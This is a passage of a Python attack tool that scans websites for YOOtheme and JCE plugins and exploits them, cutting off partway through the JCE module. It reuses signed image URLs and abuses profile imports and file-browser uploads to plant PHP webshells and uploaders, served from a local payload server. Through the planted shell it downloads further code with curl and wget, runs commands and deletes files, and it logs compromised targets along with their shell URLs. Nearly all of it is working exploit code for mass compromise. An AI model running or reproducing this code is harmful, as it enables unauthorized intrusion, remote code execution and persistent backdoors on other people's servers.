    for lk in re.findall(r'href="(https?://[^"]+|/[^"]+)"', html_text):
        absu = urllib.parse.urljoin(final_url, lk)
        if urllib.parse.urlsplit(absu).netloc != urllib.parse.urlsplit(final_url).netloc:
            continue
        if re.search(r"\.(css|js|png|jpe?g|gif|svg|ico|woff2?)$", absu, re.I):
            continue
        if absu.rstrip("/") in seen or absu.rstrip("/") == final_url.rstrip("/"):
            continue
        seen.add(absu.rstrip("/"))
        links.append(absu)
    if links:
        batch3 = fetch_many(links, timeout, ua, cap=max(2, max_pages * 2))
        for u, (st, body) in batch3.items():
            if st == 200 and body:
                found = extract_signed_urls(body.decode("utf-8", "replace"), u)
                if found:
                    return found, [f"discovery L3: link {u}"]

    return [], notes

def guess_lhost(target_host):
    if target_host in ("localhost", "127.0.0.1", "::1", "0.0.0.0"):
        return "127.0.0.1"
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect((target_host, 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"

def detect_platform(html):
    hl = html.lower()
    if "wp-content" in hl or "wp-json" in hl or "wordpress" in hl:
        return "wordpress"
    if "joomla" in hl or "/media/system/" in hl or "com_content" in hl:
        return "joomla"
    return "unknown"

def save_candidates(platform):
    if platform == "wordpress":
        cands = [
            ("wp-content/uploads", "wp-content/uploads"),
            ("images", "images"),
            ("media", "media"),
        ]
    elif platform == "joomla":
        cands = [
            ("images", "images"),
            ("media", "media"),
            ("tmp", "tmp"),
        ]
    else:
        cands = [
            ("wp-content/uploads", "wp-content/uploads"),
            ("images", "images"),
            ("media", "media"),
            ("tmp", "tmp"),
        ]
    seen, out = set(), []
    for rel, pub in cands:
        if (rel, pub) not in seen:
            seen.add((rel, pub))
            out.append((rel, pub))
    return out

def derive_save_dirs(signed, html_text, platform):
    cands = []

    def _add_dir(d):
        d = d.strip("/")
        if not d or d in (".", "..") or ".." in d.split("/"):
            return
        pair = (d, d)
        if pair not in cands:
            cands.append(pair)

    for k, v in signed.get("raw_pairs", []):
        if k != "src":
            continue
        src = urllib.parse.unquote_plus(v)
        p = urllib.parse.urlsplit(src)
        path = p.path if p.scheme else src.split("?")[0]
        path = path.lstrip("/")
        if not path or path.startswith(("http", "data:", "php:")):
            continue
        d = posixpath.dirname(path)
        if d:
            _add_dir(d)
            parent = posixpath.dirname(d)
            if parent:
                _add_dir(parent)

    cache_parent = None
    if re.search(r"wp-content/uploads/yootheme/cache", html_text or ""):
        cache_parent = "wp-content/uploads/yootheme"
    elif re.search(r"/yootheme/cache/", html_text or ""):
        m = re.search(r"(/[\w\-./]*yootheme)/cache/", html_text or "")
        if m:
            cache_parent = m.group(1).strip("/")
    elif re.search(r"images/yootheme", html_text or ""):
        cache_parent = "images/yootheme"
    if cache_parent:
        _add_dir(cache_parent)
        _add_dir(posixpath.dirname(cache_parent))

    if html_text:
        for m in re.finditer(
            r"(?:src|href|content|data-src)=[\"'](/?((?:wp-content/uploads|wp-content|"
            r"images|media|sites|files|assets)(?:/[A-Za-z0-9_.\-]+)*)/[A-Za-z0-9_.\-]+[\"'])",
            html_text,
        ):
            _add_dir(m.group(2))

    out = list(cands)
    for pair in save_candidates(platform):
        if pair not in out:
            out.append(pair)
    return out

def site_root(base):
    p = urllib.parse.urlsplit(base)
    path = p.path
    for drop in ("index.php", "admin-ajax.php", "wp-admin/admin-ajax.php"):
        if path.endswith(drop):
            path = path[: -len(drop)]
    if not path.endswith("/"):
        path += "/"
    return urllib.parse.urlunsplit((p.scheme, p.netloc, path, "", ""))

def verify_public(url, timeout, ua, want_bin=True):
    st, body, _ = http_get(url, timeout=timeout, ua=ua)
    if st == 200 and body:
        if not want_bin:
            return True
        if body[:3] in (b"\xff\xd8\xff", b"\x89PNG", b"GIF8"):
            return True
    return False

def rebuild_pathform(root, signed, new_file, extra_pairs=(), val_safe="", route_strong=True):
    base = root.rstrip("/") + "/wp-content/uploads/yootheme/cache/"
    file_part = qenc_strong(new_file) if route_strong else new_file
    q = []
    for k, v in signed["raw_pairs"]:
        q.append(qenc(k, safe=val_safe) + "=" + qenc(v, safe=val_safe))
    for k, v in extra_pairs:
        q.append(qenc(k) + "=" + qenc(v, safe=val_safe))
    return base + file_part + ("?" + "&".join(q) if q else "")

def run_vector(signed, root, platform, prof, token, key, payload_url, save_rel,
               pub_url, timeout, ua, post_check=None, attempt=0):
    notes = []
    route_name = f"{token}{attempt}-{key}.png" if attempt else f"{token}-{key}.png"
    eff_save = save_rel
    if prof["endpoint"] == "adminajax":
        eff_save = "../" + save_rel.lstrip("/")
    extras = profile_extras(payload_url, eff_save, prof)
    val_safe = "" if prof["enc"] else "/"
    route_strong = prof["enc"]
    if prof["endpoint"] == "adminajax":
        if signed["mode"] != "query" or platform != "wordpress":
            return False, False, ["admin-ajax sadece WP/sorgu-formu icin"]
        url = rebuild_adminajax(root, signed, route_name,
                                extra_pairs=extras, val_safe=val_safe,
                                route_strong=route_strong)
    elif prof["endpoint"] == "pathform":
        if platform != "wordpress":
            return False, False, ["path-form sadece WP icin"]
        url = rebuild_pathform(root, signed, route_name,
                               extra_pairs=extras, val_safe=val_safe,
                               route_strong=route_strong)
    else:
        url = rebuild(signed, route_name, extra_pairs=extras,
                      route_enc2=prof["route_enc2"], val_safe=val_safe,
                      route_strong=route_strong)
    method = prof.get("method", "GET")
    st, body, headers = http_get(url, timeout=max(timeout, 20), ua=ua,
                                 method=method, referer=root)
    notes.append(f"{prof['name']}({method}) st={st}")
    if looks_like_waf(st, headers, body):
        notes.append(f"{prof['name']} WAF-blok sinyali")
        return False, False, notes

    ok = post_check(pub_url) if post_check else verify_public(pub_url, timeout, ua)
    if ok:
        return True, True, notes
    return False, False, notes

def exploit_target(target, args, payload_server):
    res = {
        "target": target,
        "reachable": False,
        "platform": None,
        "yootheme": False,
        "signed_url": None,
        "signature_reuse": False,
        "write_proof": None,
        "rce": False,
        "rce_output": None,
        "shell_url": None,
        "uploader_url": None,
        "upload_test": False,
        "waf": None,
        "vectors": [],
        "written_files": [],
        "error": None,
        "notes": [],
    }
    full2 = args.full2
    ua = pick_ua(full2)
    slog(colorize_line(f"[~] scanning {target}"))

    final_url, status, body, headers = fetch_follow(target, timeout=args.timeout, ua=ua)
    if status is None:
        res["error"] = f"unreachable: {body.decode(errors='replace')[:120]}"
        return res
    res["reachable"] = True
    if looks_like_waf(status, headers, body):
        res["waf"] = "WAF signal (discovery stage)"
    html = body.decode(errors="replace")
    res["platform"] = detect_platform(html)
    root = site_root(final_url)

    if not getattr(args, "force_discover", False):
        home_urls = extract_signed_urls(html, final_url)
        if not home_urls and not yootheme_fingerprint(html):
            res["error"] = "no YOOtheme fingerprint (fast skip)"
            res["notes"].append("fast pre-check: chained discovery skipped")
            return res

    urls, dnotes = chained_discovery(final_url, root, html, args.timeout, ua,
                                     getattr(args, "discover_pages", 12))
    res["notes"].extend(dnotes)
    if not urls:
        res["error"] = "no signed image URL disclosed on public pages"
        res["notes"].append("YOOtheme may be active but no signed URL disclosed")
        return res

    res["yootheme"] = True
    signed = None
    for u in urls:
        s = parse_signed(u)
        if s and s["key"]:
            signed = s
            res["signed_url"] = u
            break
    if not signed:
        res["error"] = "signed URL found but could not be parsed"
        return res

    token = "yt" + rand_token(6)
    if not full2:
        if res["platform"] == "wordpress":
            trav_pub = "wp-content/uploads/"
        elif res["platform"] == "joomla":
            trav_pub = "images/"
        else:
            trav_pub = ""
        probe_file = f"{token}-{signed['key']}.php"
        trav_target = None

        def _probe_a():
            return http_get(rebuild(signed, probe_file), timeout=args.timeout, ua=ua)

        def _probe_b():
            if not trav_pub:
                return None
            f = f"../../{trav_pub}{token}t-{signed['key']}.php"
            return http_get(rebuild(signed, f, route_strong=False), timeout=args.timeout, ua=ua)

        with concurrent.futures.ThreadPoolExecutor(max_workers=2) as ex:
            fa, fb = ex.submit(_probe_a), ex.submit(_probe_b)
            st, body, hdrs = fa.result()
            rb = fb.result()

        if st == 200:
            res["signature_reuse"] = True
            res["notes"].append("reused signature accepted for renamed .php route (200)")
        elif st == 400:
            res["error"] = "signature rejected (400) — patched or different canonicalization"
            return res
        elif looks_like_waf(st, hdrs, body):
            res["waf"] = f"write probe blocked by WAF (status={st})"
            res["notes"].append(f"probe route status={st}")
        else:
            res["notes"].append(f"probe route status={st}")

        if rb:
            st2, _, hdrs2 = rb
            if st2 == 200:
                res["signature_reuse"] = True
                res["notes"].append("traversal route write accepted (200)")
            elif looks_like_waf(st2, hdrs2, b""):
                res["waf"] = f"traversal probe WAF block (status={st2})"
            if trav_pub:
                trav_target = root + trav_pub + f"{token}t-{signed['key']}.php"

        pub_candidates = []
        if res["platform"] == "wordpress":
            pub_candidates.append(root + "wp-content/uploads/yootheme/cache/" + probe_file)
        else:
            pub_candidates.append(root + "images/yootheme/cache/" + probe_file)
            pub_candidates.append(root + "media/yootheme/cache/" + probe_file)
        if trav_target:
            pub_candidates.append(trav_target)
        pub_candidates.append(root + "cache/" + probe_file)
        pub_candidates.append(root + probe_file)
        hit = verify_first_parallel(pub_candidates, args.timeout, ua)
        if hit:
            res["write_proof"] = hit
            res["written_files"].append(hit)
        if args.safe:
            return res

    tgt_host = urllib.parse.urlsplit(root).hostname
    lhost = args.lhost or guess_lhost(tgt_host)

    last_shell_body = []
    last_probe_url = []
    attempted_files = []

    def shell_check(pub, cmd=args.cmd):
        st_c, body_c, _ = http_post(pub, {"c": cmd}, timeout=args.timeout, ua=ua)
        last_shell_body.append(body_c or b"")
        return st_c == 200 and bool(re.search(rb"YT5-PWNED:\|\d", body_c or b""))

    def uploader_content_ok(pub):
        st_u, body_u, _ = http_get(pub, timeout=args.timeout, ua=ua)
        body_u = body_u or b""
        return (
            st_u == 200
            and UPLOADER_SIG in body_u
            and b"YT5-PWNED" not in body_u
            and not body_u.lstrip().startswith(b"<?php")
        )

    def uploader_check(pub):
        base = pub.rsplit("/", 1)[0]
        for ext in ("txt", "jpg", "png", "log", "shtml", "phtml", "Php", "phP"):
            probe_name = f"p{rand_token(6)}.{ext}"
            st_up, body_up, _ = http_post_multipart(
                pub, "f", probe_name, b"yt5-upload-probe", timeout=args.timeout, ua=ua
            )
            if st_up != 200 or b"OK:" not in (body_up or b""):
                continue
            p_url = base + "/" + probe_name
            st_p2, body_p2, _ = http_get(p_url, timeout=args.timeout, ua=ua)
            if st_p2 == 200 and b"yt5-upload-probe" in (body_p2 or b""):
                last_probe_url.append(p_url)
                return True
        return False

    up_token = "up" + rand_token(6)
    attempt = 0
    max_attempts = 30

    local_src = {}

    def try_payload(prof, rel, pub, name_token, payload_bytes, check_fn, kind):
        nonlocal attempt
        attempt += 1
        ext = prof.get("ext", "php")
        if kind in local_src:
            payload_url = local_src[kind]
        else:

            payload_name = rand_case(f"{name_token}.jpg")
            payload_url = f"HtTp://{lhost}:{payload_server.port}/{payload_name}"
            payload_server.serve_payload(payload_name, payload_bytes)
        target_pub = root + pub + "/" + f"{name_token}.{ext}"
        attempted_files.append(target_pub)
        wrote, ok, notes = run_vector(
            signed, root, res["platform"], prof, name_token, signed["key"],
            payload_url, f"{rel}/{name_token}.{ext}", target_pub,
            args.timeout, ua, post_check=check_fn, attempt=attempt,
        )
        res["vectors"].extend(notes)
        return ok, target_pub, notes

    dirs = derive_save_dirs(signed, html, res["platform"])
    res["notes"].append("write dirs: " + ", ".join(r for r, _ in dirs[:5]))

    def _after_shell(ok, shell_pub, prof, rel):
        if ok and not res["rce"]:
            res["rce"] = True
            res["shell_url"] = shell_pub
            res["written_files"].append(shell_pub)
            local_src["shell"] = f"{rel}/{token}.{prof.get('ext', 'php')}"
            if last_shell_body:
                res["rce_output"] = last_shell_body[-1].decode(errors="replace")
            res["notes"].append(f"RCE via {prof['name']}@{rel}")
            res["signature_reuse"] = True

    def _after_uploader(ok, up_pub, prof, rel):
        if ok and not res["uploader_url"] and uploader_content_ok(up_pub):
            res["uploader_url"] = up_pub
            res["written_files"].append(up_pub)
            local_src.setdefault("up", f"{rel}/{up_token}.{prof.get('ext', 'php')}")
            res["signature_reuse"] = True
            res["notes"].append(f"uploader verified (exec) via {prof['name']}@{rel}")
            res["upload_test"] = True
            if last_probe_url and last_probe_url[-1]:
                res["written_files"].append(last_probe_url[-1])

    sig_rejected = False
    for prof in default_profiles(full2):
        for (rel, pub) in dirs:
            if attempt >= max_attempts:
                res["notes"].append(f"attempt limit ({max_attempts}) reached")
                break

            todo = []
            if not res["rce"]:
                todo.append(("shell", token, build_polyglot_jpeg(build_php_payload(args.cmd)), shell_check))
            if full2 and not res["uploader_url"]:
                todo.append(("up", up_token, build_polyglot_jpeg(pad_payload(YT_UPLOADER_SRC)), uploader_check))
            if not todo:
                break
            fresh_notes = []
            if len(todo) == 1:
                kind, tok_, bytes_, chk = todo[0]
                ok, tpub, nts = try_payload(prof, rel, pub, tok_, bytes_, chk, kind)
                fresh_notes = nts
                if kind == "shell":
                    _after_shell(ok, tpub, prof, rel)
                else:
                    _after_uploader(ok, tpub, prof, rel)
            else:

                with concurrent.futures.ThreadPoolExecutor(max_workers=2) as ex:
                    futs = [
                        ex.submit(try_payload, prof, rel, pub, t[1], t[2], t[3], t[0])
                        for t in todo
                    ]
                    outs = [f.result() for f in futs]
                for (kind, tok_, _, _), (ok, tpub, nts) in zip(todo, outs):
                    fresh_notes.extend(nts)
                    if kind == "shell":
                        _after_shell(ok, tpub, prof, rel)
                    else:
                        _after_uploader(ok, tpub, prof, rel)

            if any("st=400" in n for n in fresh_notes):
                res["error"] = "signature rejected (400) — patched or different canonicalization"
                sig_rejected = True
                break
            if res["rce"] and (res["uploader_url"] or not full2):
                break
        if sig_rejected or (res["rce"] and (res["uploader_url"] or not full2)):
            break
        if attempt >= max_attempts:
            break

    if full2 and not res["uploader_url"] and res["rce"] and res["shell_url"]:
        up2 = "up" + rand_token(6)
        shell_dir_pub = res["shell_url"].rsplit("/", 1)[0]
        up2_pub = shell_dir_pub + "/" + f"{up2}.php"
        st_w, body_w, _ = http_post(
            res["shell_url"],
            {"w[n]": f"{up2}.php", "w[d]": base64.b64encode(YT_UPLOADER_SRC).decode()},
            timeout=args.timeout, ua=ua,
        )
        if b"WROTE:" in (body_w or b""):
            if uploader_content_ok(up2_pub):
                res["uploader_url"] = up2_pub
                res["written_files"].append(up2_pub)
                res["notes"].append("uploader written via RCE (file_put_contents)")
                probe_name = f"{up2}.txt"
                st_up, body_up, _ = http_post_multipart(
                    up2_pub, "f", probe_name, b"yt5-upload-probe",
                    timeout=args.timeout, ua=ua,
                )
                if b"OK:" in (body_up or b""):
                    p_url = up2_pub.rsplit("/", 1)[0] + "/" + probe_name
                    st_p2, body_p2, _ = http_get(p_url, timeout=args.timeout, ua=ua)
                    res["upload_test"] = st_p2 == 200 and b"yt5-upload-probe" in (body_p2 or b"")
                    if res["upload_test"]:
                        res["written_files"].append(p_url)

    if full2 and not res["uploader_url"] and res["rce"] and res["shell_url"]:
        tgt_host2 = urllib.parse.urlsplit(root).hostname
        lh2 = args.lhost or guess_lhost(tgt_host2)
        up3 = "up" + rand_token(6)
        shell_dir_pub = res["shell_url"].rsplit("/", 1)[0]
        up3_pub = shell_dir_pub + "/" + f"{up3}.php"

        up_url = f"http://{lh2}:{payload_server.port}/up.php"
        PayloadHandler.uploader_bytes = YT_UPLOADER_SRC
        for cmd in (
            f"curl -s {up_url} -o {up3}.php",
            f"wget -q {up_url} -O {up3}.php",
            f"fetch -qo {up3}.php {up_url}",
        ):
            http_post(res["shell_url"], {"c": cmd}, timeout=args.timeout, ua=ua)
            if uploader_content_ok(up3_pub):
                res["uploader_url"] = up3_pub
                res["written_files"].append(up3_pub)
                res["notes"].append(f"uploader fetched via RCE ({cmd.split()[0]})")
                break

    if full2 and not res["uploader_url"]:
        res["notes"].append("uploader deployment failed (all vectors tried)")
    if not res["rce"] and res["signature_reuse"]:
        res["notes"].append(
            "RCE absent: WAF / allow_url_fopen / hedefin PoC makinesine erisimi kapali olabilir"
        )

    if args.cleanup and (res["rce"] or res["uploader_url"]):
        base_shell = res["shell_url"]
        if base_shell:
            shell_dir = posixpath.dirname(base_shell.replace(root, "", 1).split("?")[0]).strip("/")
            up_rel = None
            if res.get("uploader_url"):
                up_rel = res["uploader_url"].replace(root, "", 1).split("?")[0].strip("/")
            rels = []
            for f in res["written_files"] + [u for u in attempted_files if u not in res["written_files"]]:
                rel = f.replace(root, "", 1).split("?")[0].strip("/")
                if not rel or rel.endswith(".php"):
                    continue
                try:
                    rp = posixpath.relpath(rel, shell_dir) if shell_dir else rel
                except ValueError:
                    rp = rel
                rels.append(rp)
            rm = "rm -f " + " ".join(rels)
            http_post(base_shell, {"c": rm}, timeout=args.timeout, ua=ua)
            res["notes"].append(f"cleanup: {rm}")
            res["notes"].append("php artifacts kept in place")
        else:

            res["notes"].append("cleanup atlandi (shell yok)")
    return res

def _first_clean_line(text):
    for ln in (text or "").splitlines():
        ln = ln.strip()
        if not ln or ln.startswith("[") or YT_MARKER.decode() in ln:
            continue
        if all(32 <= ord(ch) < 127 for ch in ln):
            return ln
    return ""

def fmt_result(r, verbose=False):
    exploited = r["rce"] or bool(r.get("uploader_url"))
    if not verbose:
        if exploited:
            parts = ["[Exploited]", r["target"]]
            if r.get("shell_url"):
                parts.append(r["shell_url"])
            if r.get("uploader_url"):
                parts.append(r["uploader_url"])
            return " | ".join(parts)
        reason = r.get("error") or "no signed URL / writable path found"
        return f"[Not Exploited] {r['target']} — {reason}"

    lines = []
    tag = "[Exploited]" if exploited else "[Not Exploited]"
    lines.append(f"{tag} {r['target']}")
    lines.append(f"    platform        : {r['platform']}")
    if r.get("waf"):
        lines.append(f"    waf             : {r['waf']}")
    lines.append(f"    signed url      : {r['signed_url']}")
    lines.append(f"    signature reuse : {r['signature_reuse']}")
    lines.append(f"    write proof     : {r['write_proof']}")
    if r["rce"]:
        lines.append(f"    shell url       : {r['shell_url']}  (POST: c=<cmd>)")
        out = (r["rce_output"] or "").strip().splitlines()
        for ln in out[:6]:
            lines.append("    | " + ln[:110])
    if r.get("uploader_url"):
        lines.append(f"    uploader url    : {r['uploader_url']}  (ANTID00T)")
        lines.append(f"    upload test     : {'OK' if r.get('upload_test') else 'n/a'}")
    if r["error"]:
        lines.append(f"    error           : {r['error']}")
    for n in r["notes"]:
        lines.append(f"    note            : {n}")
    for v in (r.get("vectors") or [])[:12]:
        lines.append(f"    vector          : {v}")
    for w in r["written_files"]:
        lines.append(f"    written         : {w}")
    return "\n".join(lines)

def is_success(r, safe_mode=False):
    return bool(r["rce"] or r.get("uploader_url") or (safe_mode and r["signature_reuse"]))

def write_output(results, path, safe_mode=False):
    ok = [r for r in results if is_success(r, safe_mode)]
    ext = os.path.splitext(path)[1].lower()
    with open(path, "w", encoding="utf-8") as fh:
        if ext == ".json":
            json.dump(ok, fh, indent=2, ensure_ascii=False)
        elif ext == ".csv":
            fh.write(
                "target,platform,rce,uploader,upload_test,shell_url,uploader_url\n"
            )
            for r in ok:
                fh.write(
                    '"{}","{}","{}","{}","{}","{}","{}"\n'.format(
                        r["target"], r["platform"], r["rce"], bool(r.get("uploader_url")),
                        r.get("upload_test", False),
                        (r["shell_url"] or "").replace('"', "'"),
                        (r.get("uploader_url") or "").replace('"', "'"),
                    )
                )
        else:
            for r in ok:
                fh.write(fmt_result(r, verbose=True) + "\n" + "-" * 78 + "\n")
    return len(ok)


_YT_LOCK  = RLock()
_YT_READY = False
_YT_SERVER = None

def _yt_boot():
    global _YT_READY, _YT_SERVER
    with _YT_LOCK:
        if _YT_READY:
            return True
        install_dns_patch(3.0, doh=True)
        install_ssl_off()
        globals()['YT_TEMPLATE'] = load_template()
        if globals()['YT_TEMPLATE'] is None:
            sprint(f'{R}[-] [YOOTHEME] polyglot template load failed{W}')
            return False
        globals()['YT_UPLOADER_SRC'] = fetch_uploader()
        if (not globals()['YT_UPLOADER_SRC']
                or len(globals()['YT_UPLOADER_SRC']) > len(YT_PLACEHOLDER)):
            globals()['YT_UPLOADER_SRC'] = YT_UPLOADER_EMBEDDED
        _YT_SERVER = PayloadServer(
            build_polyglot_jpeg(build_php_payload('id')), host='0.0.0.0', port=0)
        sprint(f'[*] [YOOTHEME] payload server on 0.0.0.0:{_YT_SERVER.port}')
        _YT_READY = True
        return True

def exploit_yootheme(base, proxy=None, timeout=15, full2=False, cmd='id', verbose=True):
    """CVE-2026-102785 — returns (ok, shell_url)."""
    if not _yt_boot():
        return False, None
    yt_args = argparse.Namespace(
        full2=full2, threads=1, timeout=timeout, cmd=cmd, safe=False,
        pages=5, discover_pages=12, force_discover=False, lhost=None,
        port=0, user_agent=None, cleanup=True, dns_timeout=3.0,
        no_doh=False, verbose=verbose,
    )
    # _yt uses urllib, not requests: proxy is honoured via env only
    if proxy:
        os.environ.setdefault('http_proxy', proxy)
        os.environ.setdefault('https_proxy', proxy)
    try:
        r = exploit_target(base, yt_args, _YT_SERVER)
    except Exception as e:
        if verbose:
            sprint(f'{R}[-] [YOOTHEME] err: {e}{W}')
        return False, None
    if verbose:
        for n in r['notes'][:6]:
            sprint(f'    [yt] {n}')
        if r.get('waf'):
            sprint(f'    [yt] waf: {r["waf"]}')
        if r.get('error'):
            sprint(f'    [yt] {r["error"]}')
    return bool(r['rce'] or r.get('uploader_url')), (r.get('shell_url') or r.get('uploader_url'))


# ══════════════════════════════════════════════════════════════════════════════
# MODULE: JCE  (CVE-2026-48907)
# ══════════════════════════════════════════════════════════════════════════════

JCE_PROBE      = b"<?= 45*69 ?>"
JCE_PROBE_GIF  = b"GIF89a\n<?= 45*69 ?>"
JCE_SHELL      = b"GIF89a\n" + SHELL_ALFA

_JCE_PHPOK      = "PHPOK_3105"
_JCE_RCE_MARKER = "JCE-RCE-CONFIRMED"


def _arith(n=4):
    """Random a,b + expected product. A page that only echoes our text can
    never produce the product, so verification cannot be spoofed."""
    a, b = random.randint(11, 97), random.randint(11, 97)
    return a, b, str(a * b)


def _probe_php(a, b, gif=False):
    body = ('<?= %d*%d ?>' % (a, b)).encode()
    return b"GIF89a\n" + body if gif else body


def _rce_proof(session, url, marker=None):
    """Require the server to compute a random product behind a random tag.

    Tag-bound so an echoed request (soft-404 reflection) or a coincidental
    substring in a port number cannot satisfy the check.
    """
    a, b, expect = _arith()
    tag = "P" + uuid.uuid4().hex[:10]
    want = "%s_%s" % (tag, expect)
    try:
        r = session.get(url, params={"c": "echo %s_$((%d*%d))" % (tag, a, b)},
                        verify=False, timeout=_TIMEOUT, allow_redirects=False)
    except Exception:
        return False
    if r.status_code != 200:
        return False
    body = (r.text or "")[:4000]
    return want in body

JCE_SHELL_IMAGES = (
    b'<?php '
    b'$x=isset($_GET["x"])?$_GET["x"]:"";'
    b'$ok=false;'
    b'foreach(["system","exec","shell_exec","passthru","popen"] as $fn){'
    b'if(function_exists($fn)&&is_callable($fn)){'
    b'$r=@$fn($x);'
    b'if(is_resource($r)){ob_start();fpassthru($r);$r=ob_get_clean();}'
    b'if($r!==false&&$r!==null){echo $r;$ok=true;break;}'
    b'}}'
    b'if(!$ok)echo "' + _JCE_PHPOK.encode() + b'";'
    b'?>'
)
JCE_SHELL_GIF_IMAGES = b"GIF89a\n" + JCE_SHELL_IMAGES

JCE_SHELL_VERIFY = (
    b'<?php echo "' + _JCE_RCE_MARKER.encode() + b'"; ?>'
)


def _jce_is_html_page(body):
    if not body:
        return False
    head = body[:2048].lower()
    return any(m in head for m in (
        '<!doctype', '<html', '<head', '<body', '<meta',
        'joomla!', '404 not found', 'page not found', 'not found',
    ))


def _jce_import_ok(resp):
    if resp.status_code != 200:
        return False
    try:
        j = resp.json()
    except (ValueError, json.JSONDecodeError):
        return False
    msgs = j.get("messages") or {}
    if not isinstance(msgs, dict):
        return False
    # JCE answers under "info", older builds under "message"/"success";
    # scan every list rather than naming one key.
    for key, val in msgs.items():
        vals = val if isinstance(val, list) else [val]
        for msg in vals:
            if isinstance(msg, str) and "imported successfully" in msg.lower():
                return True
    return False


def _jce_verify_shell(session, shell_url, probe=None, extra=None):
    """Prove PHP execution: ask the server to compute a random product.

    A page that merely reflects our request can echo the expression but never
    the product, so this cannot be spoofed by a soft-404 trap.
    """
    a, b, expect = probe or _arith()
    params = {"x": "echo $((%d*%d))" % (a, b)}
    if extra:
        params.update(extra)
    try:
        resp = session.get(shell_url, params=params, verify=False,
                           timeout=_TIMEOUT)
    except Exception:
        return False
    if resp.status_code != 200:
        return False
    body = resp.text
    if _jce_is_html_page(body):
        return False
    return expect in body


def _jce_find_token(text):
    for pattern in [
        r'<input[^>]+name="([a-f0-9]{32})"[^>]+value="1"',
        r'"csrf\.token"\s*:\s*"([a-f0-9]{32})"',
        r"Joomla\.token\s*=\s*'([a-f0-9]{32})'",
        r'<input[^>]+value="1"[^>]+name="([a-f0-9]{32})"',
    ]:
        m = re.search(pattern, text)
        if m:
            return m.group(1)
    return None

def jce_extract_csrf(session, target):
    urls = [target]
    parsed = re.match(r'^(https?://[^/]+)', target)
    if parsed and parsed.group(1) != target:
        urls.append(parsed.group(1))
    for url in urls:
        try:
            resp = session.get(url, verify=False, timeout=_TIMEOUT)
        except Exception:
            continue
        if resp.status_code >= 400:
            continue
        token = _jce_find_token(resp.text)
        if token:
            return token, url
    raise RuntimeError("CSRF token not found")

def jce_upload_tmp(session, base, token, payload):
    filename = f"jce-{uuid.uuid4().hex[:8]}.xml.php"
    resp = session.post(
        f"{base}/index.php?option=com_jce",
        data={"task": "profiles.import", token: "1"},
        files={"profile_file": (filename, payload, "application/xml")},
        verify=False, timeout=_TIMEOUT, allow_redirects=False,
    )
    if not _jce_import_ok(resp):
        return None, None
    origin = re.match(r'https?://[^/]+', base).group(0)
    return filename, f"{origin}/tmp/{filename}"

def jce_trigger_tmp(session, shell_url, probe=None):
    return _jce_verify_shell(session, shell_url, probe=probe)

def jce_import_config(session, base, token):
    nm = f"J{str(int(time.time()))[-6:]}"
    jp = json.dumps({
        "browser": {
            "filetypes": "images=jpg,jpeg,png,gif;files=php,txt,gif",
            "upload": {"max_size": "102400", "validate_mimetype": "0", "add_random": "0"},
            "features": {"upload": 1, "folder": {"rename": 1}, "file": {"rename": 1}},
        }
    })
    xml = (
        f'<?xml version="1.0"?><jce><profiles><profile>'
        f'<name>{nm}</name><published>1</published><ordering>-99999</ordering><area>0</area>'
        f'<device>desktop,tablet,phone</device><components></components><users></users>'
        f'<types>1,8</types><rows><![CDATA[[]]]></rows>'
        f'<plugins>browser,image,media,link,file</plugins>'
        f'<params><![CDATA[{jp}]]></params></profile></profiles></jce>'
    )
    try:
        resp = session.post(
            f"{base}/index.php?option=com_jce",
            files={"profile_file": ("config.xml", xml, "application/xml")},
            data={"task": "profiles.import", token: "1"},
            verify=False, timeout=_TIMEOUT,
        )
        if resp.status_code == 200:
            return _jce_import_ok(resp)
    except Exception:
        pass
    return False

def jce_rpc_upload(session, base, token, filename, data, ct):
    try:
        resp = session.post(
            f"{base}/index.php?option=com_jce&task=plugin.rpc&plugin=browser&{token}=1",
            files={"file": (filename, data, ct)},
            data={"method": "upload", "upload-dir": "", "name": filename, token: "1"},
            verify=False, timeout=_TIMEOUT,
        )
        return resp.status_code == 200
    except Exception:
        return False

def jce_rpc_rename(session, base, token, src, dst):
    rpc = json.dumps({"id": "rn", "method": "renameItem", "params": [src, dst]})
    try:
        session.post(
            f"{base}/index.php?option=com_jce&task=plugin.rpc&plugin=browser&{token}=1",
            data={"json": rpc, token: "1"},
            headers={"X-Requested-With": "XMLHttpRequest",
                     "Content-Type": "application/x-www-form-urlencoded"},
            verify=False, timeout=_TIMEOUT,
        )
    except Exception:
        pass

def jce_check_images(session, base, sn, ext, probe=None):
    """Fetch the uploaded file and require the random product in the body."""
    try:
        origin = re.match(r'https?://[^/]+', base).group(0)
        url = f"{origin}/images/{sn}.{ext}"
        if not _jce_verify_shell(session, url, probe=probe):
            return False, None
        return True, url
    except Exception:
        return False, None

def jce_upload_images(session, base, token, detect_only):
    """Upload the real shell, then prove execution with a random product."""
    sn = f"j{uuid.uuid4().hex[:8]}"
    a, b, expect = _arith()
    php_payload = JCE_SHELL_IMAGES
    gif_payload = JCE_SHELL_GIF_IMAGES

    for data, ct in [
        (php_payload,               "text/plain"),
        (gif_payload,               "image/gif"),
        (b"GIF89a\n" + php_payload, "image/gif"),
    ]:
        if jce_rpc_upload(session, base, token, f"{sn}.php", data, ct):
            time.sleep(0.3)
            ok, url = jce_check_images(session, base, sn, "php", (a, b, expect))
            if ok:
                return url

    if jce_rpc_upload(session, base, token, f"{sn}.gif", gif_payload, "image/gif"):
        time.sleep(0.3)
        ok, url = jce_check_images(session, base, sn, "gif", (a, b, expect))
        if ok:
            return url
        jce_rpc_rename(session, base, token, f"{sn}.gif", f"{sn}.php")
        time.sleep(0.3)
        for ext in ["php", "php.gif"]:
            ok, url = jce_check_images(session, base, sn, ext, (a, b, expect))
            if ok:
                return url
    return None

def exploit_jce(target, proxy=None, chk_ver=False, verbose=True, detect_only=False):
    session = requests.Session()
    session.headers["User-Agent"] = UA
    if proxy:
        session.proxies = {"http": proxy, "https": proxy}
    target = target.rstrip("/")
    try:
        token, base = jce_extract_csrf(session, target)

        # Step 1: stage a computing probe in tmp/ and require the product back
        a, b, expect = _arith()
        _, probe_url = jce_upload_tmp(session, base, token, _probe_php(a, b))
        if probe_url and jce_trigger_tmp(session, probe_url, (a, b, expect)):
            if detect_only:
                return True, probe_url
            _, shell_url = jce_upload_tmp(session, base, token, SHELL_ALFA)
            if shell_url and _jce_verify_shell(session, shell_url):
                return True, shell_url

        if jce_import_config(session, base, token):
            url = jce_upload_images(session, base, token, detect_only)
            if url:
                return True, url
            if not detect_only:
                sn2 = f"j{uuid.uuid4().hex[:8]}"
                for data, ct in [
